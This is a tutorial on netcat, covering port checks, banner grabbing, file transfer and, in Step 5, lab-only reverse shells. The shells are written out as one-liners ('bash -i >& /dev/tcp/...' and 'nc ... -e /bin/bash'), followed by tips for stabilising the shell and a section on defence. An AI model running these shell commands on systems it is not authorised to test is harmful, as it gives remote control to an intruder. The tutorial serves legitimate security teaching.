## Know — Foundations and terminology

Netcat is a small tool that reads and writes data over TCP or UDP sockets. That simple ability covers port checks, banner grabbing, manual HTTP requests, file transfer and reverse shells. It is often called the Swiss Army knife of networking. Learning the few flags that matter gives you a direct way to test what a service sends and accepts before reaching for a heavier tool.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Listener (-l)** | Netcat waits for an incoming connection on a port instead of connecting outward. |
| **Persistent (-k)** | Keeps the listener alive for more than one connection. |
| **Execute (-e)** | Runs a program, such as /bin/sh, after a connection; many modern builds disable it. |
| **ncat/socat** | Enhanced alternatives from Nmap and the socat project with TLS, proxies and more options. |
| **Reverse shell** | A target connects back to the tester's listener and attaches a shell to that connection. |
| **Bind shell** | The target listens on a port and the tester connects to it; often blocked by firewalls. |

### One tool, many jobs

Netcat (often `nc`, or `ncat`/`netcat` depending on the distro) opens a TCP or
UDP connection and pipes data through it. That simplicity is why it shows up
in every pentest: banner grabbing, port checks, file transfer, reverse shells.

This tutorial covers the flags and patterns you will actually use, and the
habits that keep you from accidentally attacking the wrong host.

### Learning objectives

- Identify open ports and grab service banners.
- Transfer files between two machines.
- Set up a listener and a reverse shell.
- Know when to use `ncat` or `socat` instead.

### Prerequisites

- `netcat` installed (`apt install netcat-openbsd` on Debian/Ubuntu, or
  `ncat` from nmap's suite).
- Two machines you control: your attack box and a lab target.
- Permission to connect to the target.

## Understand — How it works under the hood

Netcat creates a socket and links it to stdin and stdout. In connect mode, data you type goes to the remote port and data received is printed. In listen mode it accepts a connection and does the same in reverse. A banner is the data a service sends on connect. A reverse shell works because the target initiates an outbound connection that firewalls often allow, then the shell's input and output are connected to that socket. File transfer is just one side sending bytes and the other writing them to a file until the connection closes.

### How it works, step by step

1. **Check connectivity.** Use nc -zv host port to see whether a TCP port accepts connections.
2. **Grab a banner.** Connect and read what the service sends first.
3. **Send a request.** Type or pipe an HTTP or protocol request and read the response.
4. **Transfer a file.** Listener writes to a file; sender pipes the file into the connection.
5. **Use shells only in labs.** Set up a listener, trigger a reverse shell on the target and stabilise the TTY.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Step 1 — Check if a port is open

The simplest use: connect to a port and see if it answers.

```bash
nc -vz target.local 80
```

Expected output:

```text
Connection to target.local 80 port [tcp/http] succeeded!
```

If the port is closed or filtered, you will see a timeout or
`Connection refused`. `-v` gives you the verbose output; `-z` means "scan
mode" (no data sent, just check).

### Step 2 — Grab a banner

Many services announce themselves on connect. Netcat lets you read it:

```bash
nc target.local 21
```

Expected output (FTP example):

```text
220 ProFTPD 1.3.5 Server (Debian) [::ffff:10.10.10.5]
```

The banner tells you the service and version, which is often enough to pick an
exploit. Press `Ctrl+C` to close.

### Step 3 — Send data and read the response

Netcat is a pipe. Anything you type goes to the remote service; anything the
service sends comes back.

```bash
nc target.local 25
```

Then type an SMTP command:

```text
EHLO test.local
```

The server responds with its capabilities. This is how you probe services that
have no dedicated client.

### Step 4 — Transfer a file

Netcat can move a file from one machine to another with no extra software.

On the receiver (the machine that will get the file):

```bash
nc -lvnp 4444 > received.txt
```

On the sender:

```bash
cat file.txt | nc target.local 4444
```

The receiver's `nc` writes whatever it receives to `received.txt`. When the
sender closes the connection, the receiver's `nc` exits.

Flags explained:

- `-l` listen mode.
- `-v` verbose.
- `-n` no DNS resolution (faster, avoids leaks).
- `-p 4444` port to listen on.

### Step 5 — Reverse shell (lab only)

A reverse shell makes the target connect back to you, which is useful when the
target cannot reach you directly but you can reach it.

On your attack box, start a listener:

```bash
nc -lvnp 4444
```

On the target, run (Linux example):

```bash
bash -i >& /dev/tcp/your-ip/4444 0>&1
```

Or with netcat if it is installed on the target:

```bash
nc your-ip 4444 -e /bin/bash
```

You will get a shell prompt on your listener. Type `id` to confirm.

> [!WARNING]
> Reverse shells are loud and often logged. Only use them on machines you are
> authorised to test, and prefer a staged payload or a framework handler when
> you need reliability.

### Step 6 — UDP and IPv6

Netcat handles UDP with `-u`:

```bash
nc -u target.local 53
```

For IPv6, add `-6`:

```bash
nc -6 target.local 80
```

### Step 7 — When to use ncat or socat

`ncat` (from nmap) adds SSL, proxies and better scripting. `socat` is more
powerful for bridging protocols. Examples:

```bash
ncat --ssl target.local 443
socat TCP-LISTEN:8080,fork TCP:target.local:80
```

Use plain `nc` for quick checks; reach for `ncat`/`socat` when you need
encryption or protocol translation.

## Master — Advanced edge cases, chaining and defense

Professionals know Netcat's limits: no TLS, limited UDP behaviour, no proxy support, and -e missing on many builds. They switch to ncat for SSL or allow-listed builds, or socat for PTYs and port forwarding. They stabilise reverse shells with python3 -c 'import pty; pty.spawn("/bin/bash")', then set TERM and stty. They avoid bind shells where outbound filtering allows reverse connections. They understand that a listener without a source IP restriction can be reached by anyone, so they bind to the VPN address and close it after use.

### Defense and remediation

- Block outbound connections to the internet from servers that do not need them, and segment internal networks.
- Monitor for unusual listening ports and outbound shell-like connections.
- Do not depend on -e being absent as a control; enforce egress filtering and endpoint monitoring.

### Common mistakes

- Forgetting `-l` on the listener, so it tries to connect instead of listen.
- Using `-p` on the client side when you should just give the port as an
  argument.
- Leaving a listener running after the test.
- Confusing `nc` variants: `netcat-openbsd` and `ncat` have different flags.
- Sending a reverse shell to a host you do not own.

### Practice lab

1. Use `nc -vz` to check five common ports on a lab host.
2. Grab the banner from FTP (21) and SSH (22).
3. Transfer a text file from your box to the target using netcat.
4. Set up a listener and a reverse shell on a lab machine; run `id` and `whoami`.
5. Repeat the file transfer over UDP and note the difference in behaviour.

### Further reading

- `man nc` and `man ncat` on your system.
- Nmap Netcat guide — https://nmap.org/ncat/
- GTFOBins — netcat entries for shell tricks.
